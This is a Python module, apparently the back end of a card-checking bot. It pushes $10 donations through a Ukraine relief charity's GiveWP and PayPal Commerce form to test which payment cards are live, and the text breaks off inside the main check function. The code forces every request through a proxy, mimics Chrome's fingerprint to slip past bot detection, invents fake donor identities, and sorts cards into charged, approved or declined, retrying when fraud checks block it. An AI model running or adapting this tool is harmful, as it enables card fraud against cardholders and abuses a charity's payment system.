"""GiveWP + PayPal Commerce donation gate (pp_curl_cffi.py port).

Bot-facing API:
    parse_card_input(card_str) -> card dict or None
    run_check(card_str, proxy) -> result dict (strict proxy required)
    classify(result) -> charged | approved | declined | error
    should_retry(result) -> bool
"""

import base64
import binascii
import html as html_lib
import json
import re
import time
import uuid
from datetime import datetime, timezone
from decimal import Decimal, InvalidOperation

from curl_cffi import CurlMime
from curl_cffi.requests import Session
from faker import Faker

IMPERSONATE = 'chrome146'
CHROME_MAJOR = '146'
CHROME_UA = (
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
    'AppleWebKit/537.36 (KHTML, like Gecko) '
    f'Chrome/{CHROME_MAJOR}.0.0.0 Safari/537.36'
)
SEC_CH_UA = (
    f'"Chromium";v="{CHROME_MAJOR}", '
    '"Not-A.Brand";v="24", '
    f'"Google Chrome";v="{CHROME_MAJOR}"'
)
CHROME_ACCEPT_HTML = (
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,'
    'image/webp,image/apng,*/*;q=0.8,'
    'application/signed-exchange;v=b3;q=0.7'
)
CHROME_ACCEPT_ENCODING = 'gzip, deflate, br, zstd'
CHROME_ACCEPT_LANGUAGE = 'en-US,en;q=0.9'

SITE_ORIGIN = 'https://ukirelieffund.com'
FORM_URL = f'{SITE_ORIGIN}/give/bring-help-to-ukraine/'
FORM_REFERER = f'{SITE_ORIGIN}/give/bring-help-to-ukraine/?giveDonationFormInIframe=1'
AJAX_URL = f'{SITE_ORIGIN}/wp-admin/admin-ajax.php'
PAYPAL_CONFIRM_URL = (
    'https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source'
)
DONATION_AMOUNT = '10'
REQUEST_TIMEOUT = (5, 20)

DECLINED_CAPTURE_STATUSES = {'DECLINED', 'FAILED', 'DENIED'}
# Complete PayPal ProcessorResponseCode enum (Orders v2 / Payments v2).
PROCESSOR_RESPONSE_REASONS = {
    '0000': 'Approved',
    '00N7': 'CVV2 failure - possible retry with CVV',
    '0100': 'Referral',
    '0390': 'Account not found',
    '0500': 'Do not honor',
    '0580': 'Unauthorized transaction',
    '0800': 'Bad response - reversal required',
    '0880': 'Cryptographic failure',
    '0890': 'Unacceptable PIN',
    '0960': 'System malfunction',
    '0R00': 'Cancelled payment',
    '1000': 'Partial authorization',
    '10BR': 'Issuer rejected',
    '1300': 'Invalid data format',
    '1310': 'Invalid amount',
    '1312': 'Invalid transaction card issuer or acquirer',
    '1317': 'Invalid capture date',
    '1320': 'Invalid currency code',
    '1330': 'Invalid account',
    '1335': 'Invalid account - recurring',
    '1340': 'Invalid terminal',
    '1350': 'Invalid merchant',
    '1352': 'Restricted or inactive account',
    '1360': 'Bad processing code',
    '1370': 'Invalid MCC',
    '1380': 'Invalid expiration',
    '1382': 'Invalid card verification value',
    '1384': 'Invalid life cycle of transaction',
    '1390': 'Invalid order',
    '1393': 'Transaction cannot be completed',
    '5100': 'Generic decline',
    '5110': 'CVV verification failed',
    '5120': 'Insufficient funds or available credit',
    '5130': 'Invalid PIN',
    '5135': 'Declined - PIN tries exceeded',
    '5140': 'Card closed',
    '5150': 'Pickup card - special conditions',
    '5160': 'Unauthorized user',
    '5170': 'AVS verification failed',
    '5180': 'Invalid or restricted card',
    '5190': 'Soft AVS',
    '5200': 'Duplicate transaction',
    '5210': 'Invalid transaction',
    '5400': 'Expired card',
    '5500': 'Incorrect PIN - re-enter',
    '5650': 'Strong customer authentication required',
    '5700': 'Transaction not permitted',
    '5710': 'Transaction attempts exceed limit',
    '5800': 'Reversal rejected',
    '5900': 'Invalid issue',
    '5910': 'Issuer not available - not retriable',
    '5920': 'Issuer not available - retriable',
    '5930': 'Card not activated',
    '5950': 'Declined due to updated account',
    '6300': 'Account not on file',
    '7600': 'Approved - non-capture',
    '7700': '3DS error',
    '7710': 'Authentication failed',
    '7800': 'BIN error',
    '7900': 'PIN error',
    '8000': 'Processor system error',
    '8010': 'Host key error',
    '8020': 'Configuration error',
    '8030': 'Unsupported operation',
    '8100': 'Fatal communication error',
    '8110': 'Retriable communication error',
    '8220': 'System unavailable',
    '9100': 'Declined - please retry',
    '9500': 'Suspected fraud / risk decline',
    '9510': 'Security violation',
    '9520': 'Lost or stolen card',
    '9530': 'Hold - call center',
    '9540': 'Refused card',
    '9600': 'Unrecognized response code',
    'PCNR': 'Contingencies not resolved',
    'PCVV': 'CVV failure',
    'PP06': 'Account closed',
    'PPRN': 'Reattempt not permitted',
    'PPAD': 'Billing address',
    'PPAB': 'Account blocked by issuer',
    'PPAE': 'Amex disabled',
    'PPAG': 'Adult gaming unsupported',
    'PPAI': 'Amount incompatible',
    'PPAR': 'Auth result',
    'PPAU': 'MCC code',
    'PPAV': 'ARC AVS',
    'PPAX': 'Amount exceeded',
    'PPBG': 'Bad gaming',
    'PPC2': 'ARC CVV',
    'PPCE': 'CE registration incomplete',
    'PPCO': 'Country',
    'PPCR': 'Credit error',
    'PPCT': 'Card type unsupported',
    'PPCU': 'Currency used invalid',
    'PPD3': 'Secure error 3DS',
    'PPDC': 'DCC unsupported',
    'PPDI': 'Diners reject',
    'PPDV': 'Auth message',
    'PPDT': 'Decline threshold breach',
    'PPEF': 'Expired funding instrument',
    'PPEL': 'Exceeds frequency limit',
    'PPER': 'Internal system error',
    'PPEX': 'Expiry date',
    'PPFE': 'Funding source already exists',
    'PPFI': 'Invalid funding instrument',
    'PPFR': 'Restricted funding instrument',
    'PPFV': 'Field validation failed',
    'PPGR': 'Gaming refund error',
    'PPH1': 'H1 error',
    'PPIF': 'Idempotency failure',
    'PPII': 'Invalid input failure',
    'PPIM': 'ID mismatch',
    'PPIT': 'Invalid trace ID',
    'PPLR': 'Late reversal',
    'PPLS': 'Large status code',
    'PPMB': 'Missing business rule or data',
    'PPMC': 'Blocked Mastercard',
    'PPMD': 'Deprecated PPMD',
    'PPNC': 'Not supported NRC',
    'PPNL': 'Exceeds network frequency limit',
    'PPNM': 'No MID found',
    'PPNT': 'Network error',
    'PPPH': 'No phone for DCC transaction',
    'PPPI': 'Invalid product',
    'PPPM': 'Invalid payment method',
    'PPQC': 'Quasi-cash unsupported',
    'PPRE': 'Unsupported refund on pending BC',
    'PPRF': 'Invalid parent transaction status',
    'PPRR': 'Merchant not registered',
    'PPS0': 'Bank auth row mismatch',
    'PPS1': 'Bank auth row settled',
    'PPS2': 'Bank auth row voided',
    'PPS3': 'Bank auth expired',
    'PPS4': 'Currency mismatch',
    'PPS5': 'Credit card mismatch',
    'PPS6': 'Amount mismatch',
    'PPSC': 'ARC score',
    'PPSD': 'Status description',
    'PPSE': 'Amex denied',
    'PPTE': 'Verification token expired',
    'PPTF': 'Invalid trace reference',
    'PPTI': 'Invalid transaction ID',
    'PPTR': 'Verification token revoked',
    'PPTT': 'Transaction type unsupported',
    'PPTV': 'Invalid verification token',
    'PPUA': 'User not authorized',
    'PPUC': 'Currency code unsupported',
    'PPUE': 'Unsupported entity',
    'PPUI': 'Unsupported installment',
    'PPUP': 'Unsupported POS flag',
    'PPUR': 'Unsupported reversal',
    'PPVC': 'Validate currency',
    'PPVE': 'Validation error',
    'PPVT': 'Virtual terminal unsupported',
}
PAYPAL_ISSUE_REASONS = {
    'INSTRUMENT_DECLINED': 'Instrument declined',
    'PAYMENT_SOURCE_DECLINED': 'Payment source declined',
    'TRANSACTION_REFUSED': 'Transaction refused',
    'PAYMENT_DENIED': 'Payment denied',
    'CARD_EXPIRED': 'Expired card',
    'EXPIRED_CARD': 'Expired card',
    'REFERENCED_CARD_EXPIRED': 'Referenced card expired',
    'CVV_FAILURE': 'CVV verification failed',
    'INVALID_SECURITY_CODE': 'CVV verification failed',
    'INSUFFICIENT_FUNDS': 'Insufficient funds',
    'AVS_FAILURE': 'AVS verification failed',
    'PAYER_ACTION_REQUIRED': 'Payer action required (3DS / authentication)',
    'AUTHENTICATION_FAILURE': 'Strong customer authentication required',
    'PAYER_CANNOT_PAY': 'Payer cannot pay this seller / transaction',
    'PAYER_ACCOUNT_RESTRICTED': 'Payer account restricted',
    'PAYEE_ACCOUNT_RESTRICTED': 'Payee account restricted',
    'NOT_ENABLED_FOR_CARD_PROCESSING': 'Payee not enabled for card processing',
    'CARD_COUNTRY_NOT_SUPPORTED': 'Card country not supported',
    'CURRENCY_NOT_SUPPORTED_FOR_COUNTRY': 'Currency not supported for country',
    'CURRENCY_NOT_SUPPORTED_FOR_CARD_TYPE': 'Currency not supported for card type',
    'PAYEE_COUNTRY_NOT_SUPPORTED_FOR_PAYMENT_SOURCE': 'Payee country not supported for payment source',
    'ACTION_DOES_NOT_MATCH_INTENT': 'Action does not match order intent',
    'UNPROCESSABLE_ENTITY': 'Processor rejected request',
    'INVALID_ACCOUNT_STATUS': 'Invalid account status',
    'REJECTED_DUE_TO_RISK_REVERSAL': 'Rejected due to risk reversal',
    'REDIRECT_PAYER_FOR_ALTERNATE_FUNDING': 'Alternate funding required',
    'MAX_NUMBER_OF_PAYMENT_ATTEMPTS_EXCEEDED': 'Too many payment attempts',
    'ORDER_NOT_APPROVED': 'Order not approved',
    'ORDER_ALREADY_CAPTURED': 'Order already captured',
    'ORDER_ALREADY_AUTHORIZED': 'Order already authorized',
    'ORDER_ALREADY_COMPLETED': 'Order already completed',
    'AMOUNT_MISMATCH': 'Amount mismatch',
    'ITEM_TOTAL_MISMATCH': 'Item total mismatch',
    'CURRENCY_NOT_SUPPORTED': 'Currency not supported',
    'VALIDATION_ERROR': 'Validation error',
    'INVALID_REQUEST': 'Invalid request',
    'PERMISSION_DENIED': 'Permission denied',
    'RESOURCE_NOT_FOUND': 'Resource not found',
    'DUPLICATE_INVOICE_ID': 'Duplicate invoice ID',
    'SHIPPING_ADDRESS_INVALID': 'Shipping address invalid',
    'PAYEE_NOT_ENABLED_FOR_CARD_PROCESSING': 'Payee not enabled for card processing',
    'NOT_ENABLED_FOR_PAYMENT_SOURCE': 'Payment source not enabled',
    'INVALID_PARAMETER_VALUE': 'Invalid parameter value',
    'COMPLIANCE_VIOLATION': 'Compliance violation',
    'CANNOT_BILL_PAST_DUE_BALANCE': 'Cannot bill past due balance',
    'CARD_BRAND_NOT_SUPPORTED': 'Card brand not supported',
    'CARD_TYPE_NOT_SUPPORTED': 'Card type not supported',
    'CARD_NOT_SUPPORTED': 'Card not supported',
    'CARD_NUMBER_INVALID': 'Invalid card number',
    'INVALID_CARD_NUMBER': 'Invalid card number',
    'BILLING_ADDRESS_INVALID': 'Billing address invalid',
    'PAYEE_ACCOUNT_INVALID': 'Payee account invalid',
    'PAYEE_ACCOUNT_RESTRICTED': 'Payee account restricted',
}
TRANSIENT_PAYPAL_ISSUES = {
    'INTERNAL_SERVER_ERROR',
    'SERVICE_UNAVAILABLE',
    'AUTHENTICATION_FAILURE',
    'PERMISSION_DENIED',
    'INVALID_REQUEST',
    'MALFORMED_REQUEST',
    'RESOURCE_NOT_FOUND',
    # PayPal risk/payer check: retry the whole flow on a fresh proxy/session.
    'PAYER_CANNOT_PAY',
}


def readable_processor_reason(code):
    if code is None:
        return 'Unknown processor response'
    code = str(code)
    reason = PROCESSOR_RESPONSE_REASONS.get(code)
    if reason:
        return f'{reason} ({code})'
    return f'Unknown processor response ({code})'


def luhn_valid(number):
    total = 0
    for index, digit in enumerate(reversed(number)):
        value = int(digit)
        if index % 2 == 1:
            value *= 2
            if value > 9:
                value -= 9
        total += value
    return total % 10 == 0


def parse_json_response(label, resp):
    """Parse a response body or raise a descriptive error on non-JSON."""
    try:
        return resp.json()
    except ValueError as exc:
        raise RuntimeError(
            f'{label} returned non-JSON body (HTTP {resp.status_code}): {resp.text!r}'
        ) from exc


def extract_paypal_token(html):
    """Extract PayPal bearer access token from GiveWP's Braintree client token."""
    match = re.search(r'"data-client-token"\s*:\s*"([^"]+)"', html)
    if not match:
        raise RuntimeError('data-client-token not found in donation page HTML')

    encoded = match.group(1)
    padding = '=' * (-len(encoded) % 4)
    try:
        decoded = json.loads(base64.urlsafe_b64decode(encoded + padding).decode('utf-8'))
    except (ValueError, TypeError, UnicodeDecodeError, binascii.Error) as exc:
        raise RuntimeError('Failed to decode data-client-token payload') from exc

    paypal = decoded.get('paypal') if isinstance(decoded, dict) else None
    token = paypal.get('accessToken') if isinstance(paypal, dict) else None
    if not token:
        raise RuntimeError('PayPal accessToken missing from client token')
    return token


def extract_input_value(html, name):
    """Extract the value attribute for a named form input from HTML."""
    pattern = rf'name=["\']{re.escape(name)}["\'][^>]*value=["\']([^"\']*)["\']'
    match = re.search(pattern, html)
    if not match:
        # Tolerate inputs whose attributes are emitted in the reverse order.
        reverse_pattern = (
            rf'value=["\']([^"\']*)["\'][^>]*name=["\']{re.escape(name)}["\']'
        )
        match = re.search(reverse_pattern, html)
    if not match:
        raise RuntimeError(f'Form field {name!r} not found in donation page HTML')
    return html_lib.unescape(match.group(1))


def extract_price_id(html, amount):
    """Find the Give price ID matching the requested amount, or 'custom'."""
    for match in re.finditer(r'<button\b[^>]*>', html):
        tag = match.group(0)
        price = re.search(r'data-price-id=["\']([^"\']+)["\']', tag)
        value = re.search(r'value=["\']([^"\']+)["\']', tag)
        if price and value and html_lib.unescape(value.group(1)) == str(amount):
            return price.group(1)
    return 'custom'


def chrome_headers(
    *,
    accept='*/*',
    sec_fetch_dest='empty',
    sec_fetch_mode='cors',
    sec_fetch_site='same-origin',
    extra=None,
):
    """Build Chrome/Windows headers consistent with the chrome146 preset."""
    headers = {
        'sec-ch-ua': SEC_CH_UA,
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    }
    if sec_fetch_dest == 'document' and sec_fetch_mode == 'navigate':
        headers['upgrade-insecure-requests'] = '1'
    headers['user-agent'] = CHROME_UA
    headers['accept'] = accept
    headers['sec-fetch-site'] = sec_fetch_site
    headers['sec-fetch-mode'] = sec_fetch_mode
    if sec_fetch_mode == 'navigate':
        headers['sec-fetch-user'] = '?1'
    headers['sec-fetch-dest'] = sec_fetch_dest
    headers['accept-encoding'] = CHROME_ACCEPT_ENCODING
    headers['accept-language'] = CHROME_ACCEPT_LANGUAGE
    if extra:
        headers.update(extra)
    return headers


class _ProxySession(Session):
    """curl_cffi Session that forces the selected proxy on every request."""

    def __init__(self, proxy):
        if not proxy:
            raise ValueError('Proxy required')
        self._pp_proxy = {'http': proxy, 'https': proxy}
        super().__init__(
            impersonate=IMPERSONATE,
            headers=chrome_headers(),
            default_headers=False,
        )

    def get(self, *args, **kwargs):
        kwargs.setdefault('proxies', self._pp_proxy)
        return super().get(*args, **kwargs)

    def post(self, *args, **kwargs):
        kwargs.setdefault('proxies', self._pp_proxy)
        return super().post(*args, **kwargs)


def make_session(proxy=None):
    """Create a strict proxy-bound curl_cffi session."""
    if not proxy:
        raise ValueError('Proxy required')
    return _ProxySession(proxy)


def post_multipart(session, url, fields, *, headers, params=None):
    """POST multipart form fields using a fresh curl_cffi-generated boundary."""
    # curl_cffi 0.15.x rejects requests' ``files=`` API and requires multipart.
    # Creating a new CurlMime per request avoids a fixed or reused boundary.
    form = CurlMime()
    try:
        for name, value in fields.items():
            form.addpart(name, data=str(value))
        return session.post(
            url,
            params=params,
            headers=headers,
            multipart=form,
            timeout=REQUEST_TIMEOUT,
        )
    finally:
        form.close()


def validate_donation_response(resp):
    """Reject HTTP and GiveWP-level errors from the donation request."""
    if resp.status_code >= 400:
        raise RuntimeError(f'Donation request failed with HTTP {resp.status_code}.')
    if 'give_error' in resp.text:
        raise RuntimeError('Donation request was rejected; aborting.')

    try:
        payload = resp.json()
    except ValueError:
        return
    if isinstance(payload, dict) and payload.get('success') is False:
        raise RuntimeError(f'Donation request was rejected: {payload}')


def iter_dicts(node, path='$'):
    """Yield (path, dict) pairs for every dict nested in a JSON value."""
    if isinstance(node, dict):
        yield path, node
        for key, value in node.items():
            yield from iter_dicts(value, f'{path}.{key}')
    elif isinstance(node, list):
        for index, value in enumerate(node):
            yield from iter_dicts(value, f'{path}[{index}]')


def find_declined_captures(payload):
    """Return (path, capture_dict) entries whose status indicates a decline."""
    declined = []
    for path, item in iter_dicts(payload):
        status = item.get('status')
        if isinstance(status, str) and status.upper() in DECLINED_CAPTURE_STATUSES:
            declined.append((path, item))
    return declined


def text_reports_declined_capture(text):
    """Fallback detection when the approve_order body is not valid JSON."""
    normalized = text.replace('\\"', '"')
    return re.search(r'"status"\s*:\s*"DECLINED"', normalized, re.IGNORECASE) is not None


def find_payment_captures(payload):
    """Return (path, dict) pairs for capture array elements only."""
    captures = []
    for path, item in iter_dicts(payload):
        if re.search(r'\.payments\.captures\[\d+\]$', path):
            captures.append((path, item))
    return captures


def _decode_error_value(value):
    """Decode nested JSON strings/dicts returned by GiveWP or PayPal."""
    if isinstance(value, str):
        text = value.strip()
        if text[:1] in ('{', '['):
            try:
                return json.loads(text)
            except ValueError:
                return value
        return value
    return value


def readable_paypal_error(code, fallback='PayPal request failed'):
    if not code:
        return fallback
    code_upper = str(code).upper()
    reason = PAYPAL_ISSUE_REASONS.get(code_upper)
    if reason:
        return f'{reason} ({code_upper})'
    return f'PayPal error: {code_upper}'


def _error_issue_result(issue, description='', code='', http_status=422):
    issue_upper = str(issue or '').strip().upper()
    code = str(code or '').strip()
    transient = issue_upper in TRANSIENT_PAYPAL_ISSUES
    friendly = PAYPAL_ISSUE_REASONS.get(issue_upper, '')
    if not friendly and code:
        friendly = PROCESSOR_RESPONSE_REASONS.get(code, '')
    if issue_upper and friendly:
        reason = f'{friendly} ({issue_upper})'
    elif issue_upper:
        reason = (
            f'{description} ({issue_upper})'
            if description and description.lower() != issue_upper.lower()
            else (description or issue_upper)
        )
    elif code:
        reason = readable_processor_reason(code)
    else:
        reason = description or 'PayPal request failed'
    return {
        'status': 'ERROR' if transient else 'DECLINED',
        'code': code or issue_upper,
        'reason': reason,
    }


def _paypal_error_result(value, http_status=0):
    """Map a PayPal error payload (or GiveWP error) to a result dict or None."""
    value = _decode_error_value(value)
    if value is None:
        return None
    if isinstance(value, dict):
        data = value.get('data')
        if isinstance(data, dict):
            nested_source = data.get('error') if data.get('error') is not None else data
            nested = _paypal_error_result(nested_source, http_status)
            if nested:
                return nested

        details = value.get('details')
        if isinstance(details, list):
            for item in details:
                if not isinstance(item, dict):
                    continue
                issue = str(item.get('issue') or item.get('reason') or '').strip()
                description = str(item.get('description') or '').strip()
                processor = item.get('processor_response')
                code = ''
                if isinstance(processor, dict):
                    code = str(processor.get('response_code') or '').strip()
                if issue or code:
                    return _error_issue_result(issue, description, code, http_status)

        issue = str(value.get('issue') or '').strip()
        name = str(value.get('name') or '').strip()
        if issue or name.upper() in PAYPAL_ISSUE_REASONS or name.upper() in TRANSIENT_PAYPAL_ISSUES:
            description = str(value.get('description') or '').strip()
            return _error_issue_result(issue or name, description, '', http_status)

        error = value.get('error')
        if error is not None and error is not value:
            nested = _paypal_error_result(error, http_status)
            if nested:
                return nested
        for key in ('message', 'description', 'reason'):
            text = str(value.get(key) or '').strip()
            if text:
                name = str(value.get('name') or '').strip()
                if (http_status >= 500 or name in TRANSIENT_PAYPAL_ISSUES
                        or name in ('INTERNAL_SERVER_ERROR', 'SERVICE_UNAVAILABLE')):
                    return {'status': 'ERROR', 'code': name, 'reason': text, 'http_error': True}
                return {
                    'status': 'DECLINED' if http_status in (0, 200, 400, 422) else 'ERROR',
                    'code': name,
                    'reason': text,
                    'http_error': True,
                }
        return None
    if isinstance(value, str):
        text = value.strip()
        if not text:
            return None
        if text.lstrip().startswith('<'):
            return None
        # GiveWP sometimes wraps a JSON-encoded PayPal error in a string.
        if text[:1] in ('{', '['):
            nested = _paypal_error_result(text, http_status)
            if nested:
                return nested
        return {
            'status': 'ERROR' if http_status in (401, 403, 404, 429) or http_status >= 500 else 'DECLINED',
            'code': '',
            'reason': text,
            'http_error': True,
        }
    if isinstance(value, list):
        for item in value:
            nested = _paypal_error_result(item, http_status)
            if nested:
                return nested
    return None


def _response_error_result(resp, *, http_status=None):
    """Extract a PayPal decline/error result from an HTTP response body."""
    try:
        payload = resp.json()
    except ValueError:
        text = (getattr(resp, 'text', '') or '').strip()
        if text[:1] in ('{', '['):
            payload = _decode_error_value(text)
        else:
            payload = text
    status_code = resp.status_code if http_status is None else http_status
    result = _paypal_error_result(payload, status_code)
    if result is None and getattr(resp, 'text', ''):
        result = _paypal_error_result((resp.text or '').strip()[:500], status_code)
    return result


def validate_capture_response(resp, expected_order_id=None, expected_amount=DONATION_AMOUNT,
                              expected_currency='USD'):
    """Validate approve_order output and return final status + readable reason."""
    try:
        payload = resp.json()
    except ValueError as exc:
        if text_reports_declined_capture(getattr(resp, 'text', '') or ''):
            return {'status': 'DECLINED', 'reason': 'Capture declined', 'code': ''}
        err = _response_error_result(resp)
        if err:
            return err
        raise RuntimeError(
            f'Approve order returned non-JSON body (HTTP {resp.status_code}).'
        ) from exc

    if resp.status_code >= 400:
        err = _response_error_result(resp)
        if err:
            return err
        raise RuntimeError(f'Approve order failed with HTTP {resp.status_code}.')

    if isinstance(payload, dict) and payload.get('success') is False:
        data = payload.get('data') if isinstance(payload.get('data'), dict) else {}
        error = data.get('error')
        if error is None:
            data_err = _paypal_error_result(data, 422)
            if data_err:
                return data_err
            err = _paypal_error_result(payload, 422)
            if err:
                return err
            raise RuntimeError('Approve order failed (empty processor error).')
        err = _paypal_error_result(error, 422)
        if err:
            return err
        raise RuntimeError(f'Approve order failed: {error}')

    if expected_order_id:
        for path, item in iter_dicts(payload):
            if path == '$.data.order' and item.get('id') != expected_order_id:
                raise RuntimeError('Capture order ID mismatch.')

    captures = find_payment_captures(payload)
    if not captures:
        err = _paypal_error_result(payload, resp.status_code)
        if err:
            return err
        raise RuntimeError('Approve order returned no payment capture object.')

    _, capture = captures[0]
    status = str(capture.get('status', 'UNKNOWN')).upper()
    processor = capture.get('processor_response')
    code = processor.get('response_code') if isinstance(processor, dict) else None
    if code is None and isinstance(capture.get('status_details'), dict):
        code = capture['status_details'].get('response_code')
    reason = readable_processor_reason(code)
    if code is None:
        details = capture.get('status_details')
        if isinstance(details, dict):
            fallback = str(details.get('reason') or details.get('description') or '').strip()
            if fallback:
                reason = fallback

    amount = capture.get('amount') if isinstance(capture.get('amount'), dict) else {}
    currency = amount.get('currency_code')
    value = amount.get('value')
    try:
        if Decimal(str(value)) != Decimal(str(expected_amount)) or currency != expected_currency:
            raise RuntimeError('Capture amount or currency mismatch.')
    except (InvalidOperation, TypeError):
        raise RuntimeError('Capture missing or invalid amount.')

    headers = getattr(resp, 'headers', None) or {}
    debug_id = headers.get('PayPal-Debug-Id') or headers.get('Paypal-Debug-Id')
    return {
        'status': status,
        'reason': reason,
        'code': code,
        'capture_id': capture.get('id'),
        'order_id': expected_order_id,
        'amount': f'{value} {currency}',
        'processor_response': processor if isinstance(processor, dict) else {},
        'debug_id': debug_id,
    }



def _error_run_result(err: dict, http_status: int, t0: float) -> dict:
    elapsed = round((time.perf_counter() - t0) * 1000)
    reason = err.get('reason') or 'PayPal request failed'
    return {
        'status': str(err.get('status') or 'DECLINED').upper(),
        'code': str(err.get('code') or ''),
        'reason': reason,
        'message': reason,
        'response': reason,
        'http': http_status,
        'elapsed': elapsed,
    }


def parse_card_input(raw: str):
    """Parse CC|MM|YY|CVC -> card dict or None (same checks as pp_curl_cffi)."""
    parts = [p.strip() for p in str(raw or '').strip().split('|')]
    if len(parts) != 4:
        return None
    number = re.sub(r'\D', '', parts[0])
    month = parts[1].zfill(2)
    year = parts[2]
    cvc = parts[3]
    if not (12 <= len(number) <= 19) or not luhn_valid(number):
        return None
    if not (month.isdigit() and 1 <= int(month) <= 12):
        return None
    if not (year.isdigit() and len(year) in (2, 4)):
        return None
    if not (cvc.isdigit() and len(cvc) in (3, 4)):
        return None
    year4 = str(2000 + int(year)) if len(year) == 2 else year
    now = datetime.now(timezone.utc)
    if int(year4) < now.year or (int(year4) == now.year and int(month) < now.month):
        return None
    return {
        'number': number,
        'month': month,
        'year': year4,
        'expiry': f'{year4}-{month}',
        'cvc': cvc,
    }


def run_check(card_str: str, proxy: str | None = None) -> dict:
    """Run one GiveWP + PayPal Commerce check through the given proxy only."""
    if not proxy:
        raise ValueError('Proxy required')
    t0 = time.perf_counter()
    card = parse_card_input(card_str)
    if not card:
        raise ValueError('Invalid card format')

    fake = Faker()
    first_name = fake.first_name()
    last_name = fake.last_name()
    full_name = f'{first_name} {last_name}'
    email = fake.email()
    billing = None

    with make_session(proxy) as session:
        warmup_headers = chrome_headers(
            accept=CHROME_ACCEPT_HTML,
            sec_fetch_dest='document',
            sec_fetch_mode='navigate',
            sec_fetch_site='none',
            extra={'priority': 'u=0, i'},
        )
        warmup = session.get(
            FORM_URL,
            params={'giveDonationFormInIframe': '1'},
            headers=warmup_headers,
            timeout=REQUEST_TIMEOUT,
        )
        if warmup.status_code >= 400:
            raise RuntimeError(f'Warmup GET failed with HTTP {warmup.status_code}.')

        paypal_token = extract_paypal_token(warmup.text)
        form_fields = {
            'give-form-id-prefix': extract_input_value(warmup.text, 'give-form-id-prefix'),
            'give-form-id': extract_input_value(warmup.text, 'give-form-id'),
            'give-form-title': extract_input_value(warmup.text, 'give-form-title'),
            'give-current-url': extract_input_value(warmup.text, 'give-current-url'),
            'give-form-url': extract_input_value(warmup.text, 'give-form-url'),
            'give-form-minimum': extract_input_value(warmup.text, 'give-form-minimum'),
            'give-form-maximum': extract_input_value(warmup.text, 'give-form-maximum'),
            'give-form-hash': extract_input_value(warmup.text, 'give-form-hash'),
            'give-price-id': extract_price_id(warmup.text, DONATION_AMOUNT),
        }
        donation_headers = chrome_headers(
            extra={
                'origin': SITE_ORIGIN,
                'priority': 'u=1, i',
                'referer': FORM_REFERER,
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'x-requested-with': 'XMLHttpRequest',
            }
        )
        data = {
            'give-honeypot': '',
            **form_fields,
            'give-amount': DONATION_AMOUNT,
            'give_first': first_name,
            'give_last': last_name,
            'give_email': email,
            'give_comment': '',
            'payment-mode': 'paypal-commerce',
            'card_name': full_name,
            'card_exp_month': card['month'],
            'card_exp_year': card['year'],
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'give_embed_form': '1',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        donation_response = session.post(
            AJAX_URL,
            headers=donation_headers,
            data=data,
            timeout=REQUEST_TIMEOUT,
        )
        validate_donation_response(donation_response)

        multipart_fields = {
            'give-honeypot': '',
            **form_fields,
            'give-amount': DONATION_AMOUNT,
            'give_first': first_name,
            'give_last': last_name,
            'give_email': email,
            'give_comment': '',
            'payment-mode': 'paypal-commerce',
            'card_name': full_name,
            'card_exp_month': card['month'],
            'card_exp_year': card['year'],
            'give-gateway': 'paypal-commerce',
            'give_embed_form': '1',
        }
        create_order_headers = chrome_headers(
            extra={
                'origin': SITE_ORIGIN,
                'priority': 'u=1, i',
                'referer': FORM_REFERER,
                'x-requested-with': 'XMLHttpRequest',
            }
        )
        order_response = post_multipart(
            session,
            AJAX_URL,
            multipart_fields,
            headers=create_order_headers,
            params={'action': 'give_paypal_commerce_create_order'},
        )
        if order_response.status_code >= 400:
            err = _response_error_result(order_response)
            if err:
                return _error_run_result(err, order_response.status_code, t0)
            raise RuntimeError(
                f'Create order failed with HTTP {order_response.status_code}.'
            )
        order_payload = parse_json_response('Create order', order_response)
        if not isinstance(order_payload, dict) or not order_payload.get('success'):
            err = _paypal_error_result(order_payload, 422)
            if err:
                return _error_run_result(err, order_response.status_code, t0)
            raise RuntimeError(f'Create order failed: {order_payload}')
        order_data = order_payload.get('data')
        order_id = order_data.get('id') if isinstance(order_data, dict) else None
        if not order_id:
            raise RuntimeError('Create order response missing data.id.')

        confirm_headers = chrome_headers(
            sec_fetch_site='cross-site',
            extra={
                'authorization': f'Bearer {paypal_token}',
                'braintree-sdk-version': '3.32.0-payments-sdk-dev',
                'content-type': 'application/json',
                'origin': 'https://assets.braintreegateway.com',
                'paypal-client-metadata-id': uuid.uuid4().hex,
                'priority': 'u=1, i',
                'referer': 'https://assets.braintreegateway.com/',
            },
        )
        card_payload = {
            'number': card['number'],
            'expiry': card['expiry'],
            'security_code': card['cvc'],
            'name': full_name,
            'attributes': {
                'verification': {
                    'method': 'SCA_WHEN_REQUIRED',
                },
                'customer': {
                    'email_address': email,
                },
            },
        }
        if billing:
            card_payload['billing_address'] = billing
        json_data = {'payment_source': {'card': card_payload}}
        confirm_response = session.post(
            PAYPAL_CONFIRM_URL.format(order_id=order_id),
            headers=confirm_headers,
            json=json_data,
            timeout=REQUEST_TIMEOUT,
        )
        if confirm_response.status_code >= 400:
            err = _response_error_result(confirm_response)
            if err:
                return _error_run_result(err, confirm_response.status_code, t0)
            raise RuntimeError(
                f'Confirm payment failed with HTTP {confirm_response.status_code}.'
            )
        confirm_payload = parse_json_response('Confirm payment', confirm_response)
        if not isinstance(confirm_payload, dict) or confirm_payload.get('status') != 'APPROVED':
            status_val = confirm_payload.get('status') if isinstance(confirm_payload, dict) else None
            err = _paypal_error_result(confirm_payload, 422)
            if err:
                return _error_run_result(err, confirm_response.status_code, t0)
            raise RuntimeError(
                readable_paypal_error(status_val, 'PayPal order not approved')
            )

        approve_headers = chrome_headers(
            extra={
                'origin': SITE_ORIGIN,
                'priority': 'u=1, i',
                'referer': FORM_REFERER,
                'x-requested-with': 'XMLHttpRequest',
            }
        )
        approve_response = post_multipart(
            session,
            AJAX_URL,
            multipart_fields,
            headers=approve_headers,
            params={
                'action': 'give_paypal_commerce_approve_order',
                'order': order_id,
                'update_amount': '0',
            },
        )
        result = validate_capture_response(approve_response, expected_order_id=order_id)
        elapsed = round((time.perf_counter() - t0) * 1000)
        reason = result.get('reason') or 'Unknown processor response'
        return {
